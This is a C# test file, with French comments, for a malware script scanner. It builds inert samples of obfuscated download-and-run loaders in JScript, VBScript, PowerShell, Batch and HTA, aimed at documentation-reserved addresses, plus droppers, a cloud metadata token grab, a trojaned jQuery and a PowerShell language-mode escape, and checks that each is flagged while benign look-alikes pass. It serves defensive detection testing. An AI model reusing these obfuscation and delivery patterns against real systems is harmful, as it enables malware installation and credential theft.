using System.Diagnostics;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Scripts;
using Rempart.Core.Models;

namespace Rempart.Service.Cli;

/// <summary>
/// Cerveau « scripts » : imitations INOFFENSIVES de scripts camouflés (adresses réservées aux tests 192.0.2.x, jamais
/// exécutées, analysées en mémoire) et scripts sains ordinaires. Les mots sensibles sont découpés (S) pour que ce programme
/// ne contienne aucun motif d'attaque complet.
/// </summary>
internal static class ScriptBrainTests
{
    private static string S(params string[] parts) => string.Concat(parts);

    private static byte[] Text(string s) => Encoding.UTF8.GetBytes(s);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        var o = new ScanOptions
        {
            MaliciousThreshold = options.MaliciousThreshold,
            SuspiciousThreshold = options.SuspiciousThreshold,
            UseCache = false
        };

        ScanResult Scan(string script, string name) => engine.ScanBuffer(Text(script), name, o);

        void Caught(string label, string script, string name)
        {
            var r = Scan(script, name);
            var brain = r.Findings.FirstOrDefault(f => f.RuleId == ScriptBrain.RuleId);
            truth($"Cerveau scripts : {label} ({r.Score})", r.Verdict == Verdict.Malicious && brain is not null,
                "neutralisé dès l'arrivée, avec explication");
        }

        void Calm(string label, string script, string name)
        {
            var r = Scan(script, name);
            truth($"Cerveau scripts : {label} ({r.Score})", r.Verdict != Verdict.Malicious && r.Findings.All(f => f.RuleId != ScriptBrain.RuleId),
                "aucun avis du cerveau (faux positif évité)");
        }

        string url = "http://192.0.2.10/";

        // 0. Tâche planifiée écrite en toutes lettres (« -Execute 'programme' ») : rien de caché. Avec un seul autre signe, rien ne change.
        string Task(string program, string arguments) => S("$a = New-Sched", "uledTaskAction -Exe", "cute ") + program + " -Argument " + arguments + "\r\n" +
            S("Register-Sched", "uledTask -TaskName 'Sauvegarde' -Action $a -Trigger (New-Sched", "uledTaskTrigger -AtLogOn)") + "\r\n";
        string start = S("Start-", "Process") + " notepad.exe\r\n";
        Calm("tâche planifiée ordinaire, guillemets simples", start + Task("'" + S("power", "shell.exe") + "'", "'-NoProfile -File C:\\Outils\\sauvegarde.ps1'"), "planifier.ps1");
        Calm("tâche planifiée ordinaire, guillemets doubles", start + Task("\"robocopy.exe\"", "\"C:\\Photos D:\\Photos /MIR\""), "planifier2.ps1");
        Caught("tâche planifiée qui travaille sans fenêtre", start + Task("'" + S("power", "shell.exe") + "'", "'-NoProfile " + S("-Window", "Style Hid", "den") + " -File C:\\Users\\Public\\x.ps1'"), "maj.ps1");
        Caught("tâche planifiée vers un programme du dossier Public", start + Task("'C:\\Users\\Public\\maj.exe'", "'/s'"), "maj3.ps1");
        Caught("tâche planifiée après un téléchargement", S("Invoke-", "WebRequest ") + url + "x.ps1 -OutFile C:\\x.ps1\r\n" + start + Task("'" + S("power", "shell.exe") + "'", "'-File C:\\x.ps1'"), "maj2.ps1");

        // 1. JScript : objet et méthode découpés, commande en codes de caractères.
        string js = "var a = \"WS\" + \"cr\" + \"ipt\" + \".\" + \"Sh\" + \"ell\";\n" +
                    "var o = new this[\"Acti\" + \"veX\" + \"Object\"](a);\n" +
                    "var c = String.fromCharCode(112,111,119,101,114,115,104,101,108,108) + \" -w hidden -c \\\"iwr " + url + "a.txt -OutFile $env:TEMP\\\\a.txt\\\"\";\n" +
                    "o[\"Ru\" + \"n\"](c, 0, false);\n";
        Caught("JScript qui cache son objet et sa commande", js, "facture.js");

        // 2. VBScript : code entier écrit en Chr() accumulés, puis Execute.
        string hiddenVbs = S("Create", "Object(\"WScr", "ipt.She", "ll\").R", "un \"cmd /c cu", "rl -o %TE", "MP%\\x.exe ", url, "x.exe\", 0");
        var vbs = new StringBuilder("Dim s\r\n");
        foreach (char ch in hiddenVbs)
        {
            vbs.Append("s = s & Chr(").Append((int)ch).Append(")\r\n");
        }

        vbs.Append("Exe").Append("cute s\r\n");
        Caught("VBScript écrit en codes de caractères", vbs.ToString(), "commande.vbs");

        // 3. PowerShell : commande encodée en Base64 (UTF-16).
        string inner = S("I", "EX (New-Obj", "ect Net.Web", "Client).Down", "loadString('", url, "p.ps1')");
        string ps = "$e = '" + Convert.ToBase64String(Encoding.Unicode.GetBytes(inner)) + "'\r\n" +
                    S("power", "shell") + " -NoProfile -WindowStyle Hidden -EncodedCommand $e\r\n";
        Caught("PowerShell à commande encodée", ps, "mise-a-jour.ps1");

        // 4. PowerShell : codes de caractères puis exécution dynamique.
        string payload = S("iwr ", url, "q.ps1 -UseBasicParsing | i", "ex");
        string codes = string.Join(",", payload.Select(ch => ((int)ch).ToString(System.Globalization.CultureInfo.InvariantCulture)));
        Caught("PowerShell en codes de caractères", "$c = -join ((" + codes + ") | % {[char]$_})\r\n& ([scriptblock]::Create($c))\r\n", "outil.ps1");

        // 5. Batch : commande reconstituée par fragments de variables et bruit.
        var bat = new StringBuilder("@echo off\r\nset a=po\r\nset b=wer\r\nset c=shell\r\n");
        bat.Append("%a%%b%%c% -w h").Append("idden -c \"iwr ").Append(url).Append("b.exe -OutFile %TEMP%\\b.exe; start %TEMP%\\b.exe\"\r\n");
        for (int i = 0; i < 8; i++)
        {
            bat.Append("c%qz").Append(i).Append("%u%xw").Append(i).Append("%rl -o %TEMP%\\f").Append(i).Append(".txt ").Append(url).Append("f.txt\r\n");
        }

        Caught("Batch à fragments de variables", bat.ToString(), "installer.cmd");

        // 6. JScript qui transporte un programme encodé (faux programme minimal, inerte).
        var program = new byte[512];
        program[0] = (byte)'M';
        program[1] = (byte)'Z';
        BitConverter.GetBytes(0x80).CopyTo(program, 0x3C);
        program[0x80] = (byte)'P';
        program[0x81] = (byte)'E';
        string dropper = "var d = \"" + Convert.ToBase64String(program) + "\";\n" +
                         S("var x = new Active", "XObject(\"MSXML2.DOM", "Document\").createElement(\"b\"); x.dataType = \"bin.", "base64\"; x.text = d;\n") +
                         S("var s = new Active", "XObject(\"ADODB.Str", "eam\"); s.Type = 1; s.Open(); s.Write(x.nodeTyped", "Value); s.Save", "ToFile(\"C:\\\\Users\\\\Public\\\\u.exe\", 2);\n");
        Caught("JScript qui transporte un programme", dropper, "document.js");

        // 7. Script gonflé (2 Mo de lignes inutiles) avec la commande cachée au milieu : dépliage borné dans le temps.
        var big = new StringBuilder();
        for (int i = 0; i < 26_000; i++)
        {
            big.Append("var q").Append(i).Append(" = \"").Append((i * 7919 % 100_000).ToString("D5", System.Globalization.CultureInfo.InvariantCulture))
                .Append("kxqzvbnmlpoiuytrewq\"; // ").Append(i % 13 == 0 ? "remplissage sans aucun sens\n" : "\n");
            if (i == 13_000)
            {
                big.Append(js);
            }
        }

        var sw = Stopwatch.StartNew();
        var padded = Scan(big.ToString(), "LPO-2026-0042.js");
        truth($"Cerveau scripts : script gonflé de 2 Mo ({padded.Score}, {sw.Elapsed.TotalSeconds:F1} s)",
            padded.Verdict == Verdict.Malicious && sw.Elapsed < TimeSpan.FromSeconds(20), "neutralisé, sans y passer des minutes");

        // Dépliage : chaque procédé reconnu.
        var reversed = ScriptBrain.Examine("Dim t\r\nt = StrReverse(\"" + new string(S("cmd /c ", "whoami").Reverse().ToArray()) + "\")\r\n", ".vbs");
        truth("Déplieur : texte inversé (VBScript)", reversed.Unfold.Techniques.Contains(ScriptUnfolder.TReverse) &&
                                                     reversed.Unfold.Commands.Any(c => c.Contains("whoami", StringComparison.Ordinal)), "commande retrouvée");
        var markers = ScriptBrain.Examine("var u = \"h#t#t#p#:#/#/#1#9#2#.#0#.#2#.#1#0#/#z#.#e#x#e#\".split(\"#\").join(\"\");\n", ".js");
        truth("Déplieur : caractères parasites retirés (JScript)", markers.Unfold.Techniques.Contains(ScriptUnfolder.TMarkers) &&
                                                                     markers.Unfold.Normalized.Contains(url + "z.exe", StringComparison.Ordinal), "adresse retrouvée");
        var format = ScriptBrain.Examine("$n = \"{2}{0}{1}\" -f 'ke-Exp','ression','Invo'\r\n", ".ps1");
        truth("Déplieur : texte réordonné (PowerShell -f)", format.Unfold.Normalized.Contains(S("Invoke-", "Expression"), StringComparison.Ordinal),
            "nom de commande retrouvé");
        var replaced = ScriptBrain.Examine("$a = 'NeXXXw-ObjXXXect' -replace 'XXX',''\r\n", ".ps1");
        truth("Déplieur : -replace (PowerShell)", replaced.Unfold.Normalized.Contains("New-Object", StringComparison.Ordinal), "texte rétabli");

        // 8. Fichier de commandes Batch nommé « .ps1 » (type annoncé faux) : télécharge une archive, la décompresse dans un dossier
        //    de l'utilisateur, puis lance le programme qu'elle contient. Lu dans son vrai langage.
        string kong = "@echo off\r\n" +
                      "for /f \"tokens=3\" %%a in ('reg query \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Shell Folders\" /v \"Local AppData\" ^| find \"REG_\"') do set d=%%a\r\n" +
                      "cd /d \"%d%\" || exit /b 1\r\n" + S("cu", "rl -s -L -o pkg.zip ", url, "pkg.zip\r\n") +
                      "if errorlevel 1 (echo dl fail>>r.log & exit /b 1)\r\n" + S("ta", "r -xf pkg.zip\r\n") + "if not exist vclreg.exe exit /b 1\r\n" +
                      S("sta", "rt \"\" vclreg.exe\r\n");
        truth("Déplieur : Batch déguisé en .ps1 lu comme du Batch", ScriptUnfolder.Detect(kong, ".ps1") == ScriptLanguage.Batch, "langage d'après le contenu");
        // Sans contexte, alerte (70) : un fichier de commandes peut installer un outil honnête. Arrivé d'Internet (marque du Web,
        // +10), il atteint le seuil d'arrêt (80) : c'est le cas réel.
        var kongScan = Scan(kong, "correctif.ps1");
        truth($"Cerveau scripts : Batch déguisé qui télécharge, décompresse et lance ({kongScan.Score})",
            kongScan.Score >= 70 && kongScan.Score + 10 >= o.MaliciousThreshold && kongScan.Findings.Any(f => f.RuleId == ScriptBrain.RuleId),
            "signalé dès l'arrivée, arrêté s'il vient d'Internet");

        // 9. Batch qui lance PowerShell sans fenêtre avec un script où chaque mot utile est noyé dans des lettres parasites
        //    (un caractère gardé sur cinq), comme les chargeurs GuLoader et Remcos.
        static string Stride(string clear)
        {
            var sb = new StringBuilder("qzkw");
            foreach (char ch in clear)
            {
                sb.Append(ch).Append("xqvz");
            }

            return sb.ToString();
        }

        string strided = "function Plsening ($Dossers) { $Stamtavle = 4; do { $Dagudflugts += $Dossers[$Stamtavle]; $Stamtavle += 5 } until (!$Dossers[$Stamtavle]); $Dagudflugts }; " +
                         "$Kommando = Plsening '" + Stride(S("i", "ex")) + "'; $arb = New-Object -ComObject (Plsening '" + Stride(S("Msxml2.XML", "HTTP")) + "'); " +
                         "$arb.open('GET', (Plsening '" + Stride(url + "Vesterbro.bin") + "'), $false); $arb.send(); .($Kommando) $arb.responseText";
        Caught("Batch qui lance un PowerShell aux mots noyés", "@echo off\r\n" + S("start /min power", "shell.exe -windowstyle hid", "den \"") + strided + "\"\r\nexit\r\n",
            "Remise.bat");
        var decoded = ScriptBrain.Examine(strided.Replace("; ", ";\r\n", StringComparison.Ordinal), ".ps1");
        truth("Déplieur : un caractère sur cinq (PowerShell)", decoded.Unfold.Techniques.Contains(ScriptUnfolder.TStride) &&
                                                               decoded.Unfold.Normalized.Contains(url + "Vesterbro.bin", StringComparison.Ordinal), "adresse retrouvée");
        string forLoop = "function Tyre ($Laks){ $Ord = ''; For ($Idx = 4; $Idx -lt $Laks.Length - 1; $Idx += 5) { $Ord = $Ord + $Laks.Substring($Idx, 1) }; $Ord }\r\n" +
                         "$Bevis = Tyre '" + Stride(S("i", "ex")) + "'\r\n$Kilde = New-Object -ComObject (Tyre '" + Stride(S("Msxml2.XML", "HTTP")) + "')\r\n" +
                         "$Kilde.open('GET', (Tyre '" + Stride(url + "k.bin") + "'), $false)\r\n$Kilde.send()\r\n& ($Bevis) $Kilde.responseText\r\n";
        Caught("PowerShell aux mots noyés (Substring)", forLoop, "Faktura.ps1");

        // 9 bis. PowerShell qui se relance hors de ses limites, ou qui recompose l'opération servant à déchiffrer (labo du 29/12, n° 36).
        string[] disguised =
        {
            "function dec($a,$b){[Byte]((-bnot($a-band$b))-band(-bnot((-bnot$a)-band(-bnot$b))))}", "$x = ($o[$i] -bor $k) - ($o[$i] -band $k)",
            "$x = ($n + $m) - 2 * ($n -band $m)", "$r = (($p -band (-bnot $q)) -bor ((-bnot $p) -band $q)) -band 0xFF", "[int]$z=($u -bor $v) `\n -band -bnot ($u -band $v)",
            "$x = ($o[$i] -bor<# note #> $k) - ($o[$i] -band $k)"
        };
        string[] honest =
        {
            "$reseau = $ip -band $masque; $fin = $ip -bor (-bnot $masque)", "$v = ($a -band 0xF0) -bor ($b -band 0x0F)", "if (($droits -band $voulu) -eq $voulu) { $ok = $true }",
            "$bits = $drapeaux -band (-bnot $retire) -bor $ajoute", "$t = ($largeur + $marge) * 2 - ($bord + 1)", "$m = ($haut -shl 8) -bor $bas", "$c = $a -bxor $b", ""
        };
        truth("Déchiffrement déguisé : toutes les écritures reconnues", disguised.All(DisguisedXor.In), $"{disguised.Length} façons de l'écrire");
        string Many(string piece, int chars) => string.Concat(Enumerable.Repeat(piece, chars / piece.Length));
        string[] traps =
        {
            Many("(", 1_900_000) + "$a -band $b", Many("$a -band $b + ", 1_900_000), string.Concat(Enumerable.Range(0, 200_000).Select(n => $"$v{n} -bor ")),
            Many("(($a -bor $b) - ($a -band $c));", 1_900_000), Many("-bnot ", 1_900_000) + "$a -band $b", Many("<#", 1_900_000) + " -band ", Many("$a[", 1_900_000) + " -band $b",
            Many("($a -bor $b) - ($a -band ($b + 0)) * 1 + ", 1_900_000)
        };
        var clock = System.Diagnostics.Stopwatch.StartNew();
        long[] times = traps.Select(t => { clock.Restart(); DisguisedXor.In(t); return clock.ElapsedMilliseconds; }).ToArray();
        truth("Scripts piégés : l'analyse ne traîne pas", times.All(t => t < 4_000), $"{times.Max()} ms au plus pour 1,9 million de lettres ({string.Join(", ", times)})");
        truth("Déchiffrement déguisé noyé derrière 5 000 faux calculs : retrouvé", DisguisedXor.In(Many("$q = ($a -band 0xF0) -bor ($b -band 0x0F);\r\n", 220_000) + disguised[1]), "aucune limite à épuiser");
        truth("Calculs honnêtes laissés tranquilles", !honest.Any(DisguisedXor.In), "masques de réseau, drapeaux, couleurs, écriture normale");
        string breaks = S("if($ExecutionContext.SessionState.Lang", "uageMode -ne 'Full", "Language'){$r=[Management.Automation.Runspaces.RunspaceFactory]::Create", "Runspace();$r.Open();$p=$r.CreatePipeline();") +
                        S("$p.Commands.Add", "Script((Get-", "Content -Path $MyInvo", "cation.MyCommand.Path -Raw));$p.Invoke();return};\r\n");
        var freed = ScriptBrain.Examine(breaks + disguised[0] + "\r\n", ".ps1").Finding;
        truth("PowerShell qui se relance hors de ses limites", freed is { Score: >= 80 } && ScriptBrain.Examine(breaks, ".ps1").Finding is { Score: >= 50 and < 80 } &&
              ScriptBrain.Examine(disguised[0] + "\r\n", ".ps1").Finding is { Score: >= 50 and < 80 }, $"{freed?.Name} {freed?.Score}/100");
        truth("PowerShell qui regarde ses limites et s'arrête : laissé tranquille",
              ScriptBrain.Examine(S("if ($ExecutionContext.SessionState.Lang", "uageMode -ne 'Full", "Language') { Write-Warning 'Mode limité'; return }\r\nGet-ChildItem $HOME\r\n"), ".ps1").Finding is null, "aucun avis");

        // 10. HTA qui transporte un gros contenu encodé (illisible, comme une charge chiffrée), le décode, l'enregistre puis le lance.
        var noise = new byte[13_000];
        new Random(7).NextBytes(noise);
        string carrier = "<html><head><HTA:APPLICATION WINDOWSTATE=\"minimize\"/></head><body>\r\n<script language=\"VBScript\">\r\n" +
                         "Dim d : d = \"" + Convert.ToBase64String(noise) + "\"\r\n" +
                         S("Set x = CreateObject(\"Msxml2.DOM", "Document\").createElement(\"b\") : x.DataType = \"bin.", "base64\" : x.Text = d\r\n") +
                         S("Set st = CreateObject(\"ADODB.Str", "eam\") : st.Type = 1 : st.Open : st.Write x.NodeTypedValue\r\n") +
                         S("st.Save", "ToFile \"C:\\Users\\Public\\upd.dat\", 2\r\n") +
                         S("CreateObject(\"WScr", "ipt.Shell\").Run \"rund", "ll32 C:\\Users\\Public\\upd.dat,Start\", 0\r\n") + "</script></body></html>\r\n";
        Caught("HTA qui transporte un gros contenu encodé", carrier, "Avis.hta");

        // 11. Le même Batch, avec le chemin complet de l'interpréteur (avec ou sans guillemets) : c'est le même code caché.
        string home = S("%SystemRoot%\\System32\\Windows", "PowerShell\\v1.0\\power", "shell.exe");
        Caught("Batch qui donne le chemin complet de l'interpréteur", "@echo off\r\nstart /min \"\" \"" + home + "\" -windowstyle hidden \"" + strided + "\"\r\nexit\r\n", "Bon.bat");
        Caught("Batch qui donne ce chemin sans guillemets", "@echo off\r\nstart /min " + home + " -windowstyle hidden \"" + strided + "\"\r\nexit\r\n", "Bon.cmd");

        // 12. Pages HTA de quelques lignes.
        string lure = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads", "essai.hta");
        var small = Scan("<html><script language=\"JScript\">" + S("var x=new Active", "XObject(\"MSXML2.XML", "HTTP\");x.open(\"GET\",\"") + url + S("a\",false);x.send();") +
            S("var f=new Active", "XObject(\"Scripting.FileSystem", "Object\");var s=f.CreateText", "File(\"C:\\\\Users\\\\Public\\\\a.txt\",true);s.Write(x.responseText);s.Close();") + "</script></html>", lure);
        truth($"Cerveau scripts : page HTA qui télécharge puis enregistre ({small.Score})", small.Score >= o.SuspiciousThreshold && small.Findings.Any(f => f.RuleId == ScriptBrain.RuleId), "au moins une alerte");

        WebTests(truth, url);

        // 14. Défauts vus au labo le 18/12 au soir : contenu encodé en morceaux, textes chiffrés octet par octet, PowerShell caché
        // par un mot parasite dans un VBScript, jeton d'un serveur en nuage, bibliothèque web piégée.
        string filler = "Write-Output 'essai'\n" + string.Concat(Enumerable.Range(1, 120).Select(k => $"# ligne sans effet numero {k} {k * 7919:X}\n"));
        string whole = Convert.ToBase64String(Text(filler));
        var pieces = Enumerable.Range(0, 25).Select(k => whole.Substring(k * (whole.Length / 25), k == 24 ? whole.Length - 24 * (whole.Length / 25) : whole.Length / 25)).ToList();
        string list = "$p = @(\r\n" + string.Join(",\r\n", pieces.Select(p => "'" + p + "'")) + "\r\n)\r\n";
        Caught("programme encodé coupé en vingt-cinq morceaux", list + S("$b = [Convert]::From", "Base64String(($p -join ''))\r\n& ([Script", "Block]::Create([Text.Encoding]::UTF8.GetString($b)))\r\n"), "outil.ps1");
        Calm("liste d'images encodées", list + S("$n = 0; foreach ($i in $p) { [IO.File]::WriteAllBytes(\"icone$n.png\", [Convert]::From", "Base64String($i)); $n++ }\r\n"), "icones.ps1");

        string Bytes(string t) => "@(" + string.Join(",", t.Select((c, k) => k % 2 == 0 ? $"0x{c ^ 222:X2}" : $"({(c ^ 222) / 2}+{(c ^ 222) - (c ^ 222) / 2})")) + ")";
        string[] secret = [S("System.Net.Web", "Client"), S("System.Reflec", "tion.Assembly"), url + "a", "UTF8", "bonjour", "GetString"];
        Caught("textes chiffrés octet par octet", "function Zeta { param($b) $s=''; for($i=0;$i -lt $b.Length;$i++){ $s += [char]($b[$i] -bxor 222) }; return $s }\r\n" +
            string.Concat(secret.Select((t, k) => $"$v{k} = Zeta ({Bytes(t)})\r\n")), "compte.ps1");
        Calm("somme de contrôle d'une liste d'octets", "function Get-Somme([byte[]]$b) { $s = 0; foreach ($o in $b) { $s = $s -bxor $o }; return $s }\r\nGet-Somme @(0x01,0x02,0x03,0x10)\r\nGet-Somme @(12,13,14)\r\n", "somme.ps1");

        string masked = ("function Duis($Con){$Orn=4;do{$Eff+=$Con[$Orn];$Orn+=5}until(!$Con[$Orn]);return $Eff}; function Autre($a){ return $a }; $x=Duis 'abcdoefghoijkl'; Write-Output $x; " +
                         string.Join("; ", Enumerable.Range(1, 12).Select(k => $"$bonjour{k} = {k}"))).Replace("o", "Caps", StringComparison.Ordinal);
        Caught("PowerShell caché dans un VBScript par un mot parasite", "Afk = \"\"\r\n" + string.Concat(masked.Chunk(30).Select(p => "'bruit\r\nAfk = Afk + \"" + new string(p) + "\"\r\n")) +
            S("Afk = Replace(Afk, \"Caps\", \"o\")\r\nSet Oq = CreateObject(\"Shell.Appli\" & \"cation\")\r\nOq.ShellExec", "ute \"power", "shell.exe\", Chr(34) & Afk & Chr(34), \"\", \"\", 0\r\n"), "Commande.vbs");
        Calm("VBScript qui écrit un rapport", "Html = \"<html>\"\r\n" + string.Concat(Enumerable.Range(1, 20).Select(k => $"Html = Html & \"<p>Ligne {k} : @NOM@ a fini</p>\"\r\n")) +
            "Html = Replace(Html, \"@NOM@\", \"Jean\")\r\nSet f = CreateObject(\"Scripting.FileSystemObject\").CreateTextFile(\"rapport.html\", True)\r\nf.Write Html\r\nf.Close\r\n", "rapport.vbs");

        string cloud = S("http://169.254.", "169.254/metadata/");
        Caught("jeton d'un serveur en nuage déposé dans un dossier web", "$r = Invoke-WebRequest -Uri '" + cloud + "identity/oauth2/token?api-version=2018-02-01' -Headers @{Metadata='true'}\r\n$r.Content | Out-File C:\\inetpub\\wwwroot\\t.txt\r\n", "t.ps1");
        Calm("jeton d'un serveur en nuage utilisé sur place", "$j = Invoke-RestMethod -Headers @{Metadata='true'} -Uri '" + cloud + "identity/oauth2/token?api-version=2018-02-01'\r\n" +
            "Invoke-RestMethod -Headers @{ Authorization = \"Bearer $($j.access_token)\" } -Uri 'https://management.azure.com/subscriptions'\r\n", "azure.ps1");

        string library = "/*! jQuery v3.7.1 | (c) OpenJS Foundation */\n!function(e,t){\"use strict\";" + string.Concat(Enumerable.Repeat("var a=[],r=Object.getPrototypeOf;function i(e){return e}", 120)) + "}(window);\n";
        Caught("jQuery piégé pour les téléphones", "if (window.matchMedia(\"(pointer:coarse)\").matches) { location.replace(\"https://essai.invalid/jeu\"); }\n" + library, "jquery.min.js");
        Calm("jQuery d'origine", library + "document.getElementById(\"aller\").onclick = function () { location.href = \"https://essai.invalid/compte\"; };\n", "jquery.min.js");

        // Installation officielle d'un outil connu : notée, plus comptée comme un virus. À une autre adresse : toujours arrêtée.
        string Tools(string address) => "@echo off\r\n" + S("power", "shell.exe -NoProfile -ExecutionPolicy Bypass -Command i", "ex ((New-Object System.Net.Web", "Client).Download", "String('") + address + "')); choco upgrade -y python\r\n";
        var official = Scan(Tools("https://community.chocolatey.org/install.ps1"), "install_tools.bat");
        var elsewhere = Scan(Tools("https://community.chocolatey.org.essai.invalid/install.ps1"), "install_tools.bat");
        truth($"Installation officielle d'un outil connu ({official.Score}, ailleurs {elsewhere.Score})", official.Verdict == Verdict.Clean && elsewhere.Score >= 75, "permise à l'adresse de l'éditeur seulement");

        // 15. Défauts vus au labo le 18/12 au soir (2) : mots piochés lettre par lettre, fichier de commandes qui vérifie sa taille,
        // page HTA invisible, VBScript gonflé qui se recopie.
        void Doubted(string label, string script, string name)
        {
            var r = Scan(script, name);
            truth($"Cerveau scripts : {label} ({r.Score})", r.Score >= Rempart.Service.Shields.FileSystemShield.ScriptIsolation && r.Findings.Any(f => f.RuleId == ScriptBrain.RuleId),
                "mis de côté s'il vient d'Internet, avec explication");
        }

        const string alphabet = "TgoubsStr^n47%=x97BG-irety5uIcNWCdmDlaSvhpMEk.wf ";
        string Pick(string word) => string.Join(",", word.Select(c => alphabet.IndexOf(c, StringComparison.Ordinal)));
        string picked = "$xhj='" + alphabet + "';\r\n" + string.Concat(new[] { "Substring", "Get-Item", "bonjour".Replace("j", "t", StringComparison.Ordinal), "Content" }
            .Select((w, k) => $"$m{k}=-join(@({Pick(w)})|%{{$xhj[$_]}});\r\n")) + "& $m1 'C:\\essai.txt'\r\n";
        Doubted("mots piochés lettre par lettre dans un texte mélangé", picked, "outil.ps1");
        Calm("mot de passe tiré au hasard dans un alphabet", "$a='abcdefghijkmnpqrstuvwxyz23456789'\r\n$mdp = -join (1..12 | ForEach-Object { $a[(Get-Random -Maximum $a.Length)] })\r\nWrite-Output $mdp\r\n", "motdepasse.ps1");
        Calm("trois premières lettres d'un nom", "$nom = 'Bonjour'\r\n$court = -join $nom[0,1,2]\r\nWrite-Output $court\r\n", "nom.ps1");

        string steps = string.Concat(Enumerable.Range(1, 30).Select(k => $"if !xa51c! equ {k} call :_{k % 10}s{k * 3 % 10}f{k}m\r\n"));
        Caught("fichier de commandes qui vérifie sa taille", "@echo off\r\nsetlocal enabledelayedexpansion\r\nif %~z0 lss 4000 exit /b\r\nset xa51c=1\r\n" + steps, "facture.bat");
        Calm("fichier de commandes qui vérifie la taille d'un autre", "@echo off\r\nfor %%f in (*.log) do if %%~zf gtr 1000000 del \"%%f\"\r\nif \"%1\"==\"\" goto aide\r\nif %niveau% equ 1 call :un\r\nif %niveau% equ 2 call :deux\r\ngoto :eof\r\n:aide\r\necho usage\r\n", "menage.bat");

        Calm("grand menu", "@echo off\r\nset /p choix=Choix : \r\n" + string.Concat(Enumerable.Range(1, 40).Select(k => $"if %choix%=={k} goto :menu{k}\r\n")) + "goto :eof\r\n", "menu.bat");

        string tag = "<html><head><hta:application id=\"a\" showintaskbar=\"no\" windowstate=\"minimize\" caption=\"no\" border=\"none\"/><script language=\"VBScript\">\r\n";
        Doubted("page HTA invisible aux milliers de blancs", tag + new string('\t', 3000) + "\r\nx = 1\r\n</script></head></html>", "propre.hta");
        Calm("application HTA ordinaire", "<html><head><hta:application id=\"outil\" applicationname=\"Inventaire\" singleinstance=\"yes\" showintaskbar=\"yes\"/><script language=\"VBScript\">\r\nSub Bonjour\r\nMsgBox \"Bonjour\"\r\nEnd Sub\r\n</script></head><body onload=\"Bonjour\"></body></html>", "inventaire.hta");

        string unused = string.Concat(Enumerable.Range(1, 3500).Select(k => $"inutile{k * 31}x = \"{k * 7919:X}\"\r\n"));
        Doubted("VBScript gonflé qui se recopie sans fenêtre", unused + S("Set f = CreateObject(\"Scripting.FileSystemObject\")\r\nf.Copy", "File WScript.Script", "FullName, \"C:\\Users\\Public\\essai.vbs\", True\r\nSet w = CreateObject(\"WScript.Shell\")\r\nw.Run \"notepad.exe\", 0, False\r\n"), "photo.vbs");

        // 16. Labo du 19/12 (n° 51) : court script qui prend un programme à une adresse en chiffres, le lance sans fenêtre et ouvre un
        // document pour détourner l'attention. Les adresses d'essai sont réservées à la documentation (RFC 5737).
        string Deliver(string address, string start, string document) => S("$ErrorActionPreference='SilentlyContinue'\r\n$w='", address, "'\r\n$d=Join-Path $env:TEMP 'essai9'\r\n",
            "New-Item -ItemType Directory -Force -Path $d | Out-Null\r\nInvoke-Web", "Request \"$w/outil.exe\" -Out", "File \"$d\\outil.exe\" -UseBasicParsing\r\n") +
            (document.Length == 0 ? "" : S("Invoke-Web", "Request \"$w/", document, "\" -Out", "File \"$d\\", document, "\" -UseBasicParsing\r\n")) +
            S("Start-", "Process \"$d\\outil.exe\"", start, "\r\n") + (document.Length == 0 ? "" : S("Start-", "Process \"$d\\", document, "\"\r\n"));
        Caught("programme d'une adresse en chiffres, lancé caché, document leurre", Deliver("http://203.0.113.90:8090", " -WindowStyle Hidden", "facture.pdf"), "facture.ps1");
        Caught("programme d'une adresse en chiffres, lancé sans fenêtre", Deliver("http://203.0.113.90:8090", " -WindowStyle Hidden", ""), "maj.ps1");
        Doubted("programme d'une adresse en chiffres, lancé normalement", Deliver("http://203.0.113.90:8090", "", ""), "outil.ps1");
        Calm("installation depuis un serveur du réseau local", Deliver("http://192.168.1.20:8090", " -WindowStyle Hidden", ""), "deploiement.ps1");
        Calm("installation depuis le site d'un éditeur", Deliver("https://essai.invalid", " -ArgumentList '/S' -Wait", ""), "installation.ps1");
        Calm("programme téléchargé d'une adresse en chiffres, jamais lancé", S("Invoke-Web", "Request 'http://203.0.113.90/outil.exe' -Out", "File 'C:\\Temp\\outil.exe'\r\nGet-FileHash 'C:\\Temp\\outil.exe'\r\n"), "copie.ps1");
        var live = ScriptTransfer.Analyze(Deliver("http://203.0.113.90:8090", " -WindowStyle Hidden", "facture.pdf"), fromFile: true);
        var module = ScriptTransfer.Analyze("function Get-Outil {\r\n" + Deliver("http://203.0.113.90:8090", " -WindowStyle Hidden", "") + "}\r\n", fromFile: true);
        truth($"Script en marche : le même, vu pendant son exécution ({live?.Score ?? 0}, dans une fonction {module?.Score ?? 0})", live is { Score: >= 80 } && module is { Score: <= 60 }, "arrêté ; pause seulement s'il ne fait que définir une fonction");

        // Labo du 27/12 (n° 24) : l'adresse est dans une liste, le programme dans une archive ; le script installe ce qu'il y trouve.
        string Packed(string address, string open, string run) => S("[Net.ServicePoint", "Manager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12\r\n$zip=Join-Path $env:TEMP 'essai_download.zip'\r\n",
            "$dossier=Join-Path $env:APPDATA 'essai'\r\n$urls=@(\r\n  '", address, "/lot/a'\r\n)\r\nforeach($u in $urls){\r\n  try { $wc=New-Object Net.Web", "Client\r\n    $wc.Download", "File($u,$zip) }",
            " catch { Invoke-Web", "Request -Uri $u -Out", "File $zip -UseBasicParsing }\r\n}\r\n", open, "$msi=Get-ChildItem $dossier -Recurse -Filter *.msi | Select-Object -First 1\r\n", run);
        string opened = S("Expand-", "Archive -LiteralPath $zip -DestinationPath $dossier -Force\r\n");
        string installs = S("$arg='/i \"' + $msi.FullName + '\" /qn /norestart'\r\nStart-", "Process msiexec.exe -ArgumentList $arg -Wait\r\n");
        Caught("archive prise à une adresse en chiffres, installée sans rien montrer", Packed("https://203.0.113.90", opened, installs), "verification.ps1");
        Caught("archive prise sans vérifier le certificat du serveur", S("[Net.ServicePoint", "Manager]::ServerCertificate", "ValidationCallback={$true}\r\n") + Packed("https://203.0.113.90", opened, S("Start-", "Process $msi.FullName\r\n")), "controle.ps1");
        Doubted("archive prise à une adresse en chiffres, programme lancé normalement", Packed("https://203.0.113.90", opened, S("Start-", "Process $msi.FullName\r\n")), "outil.ps1");
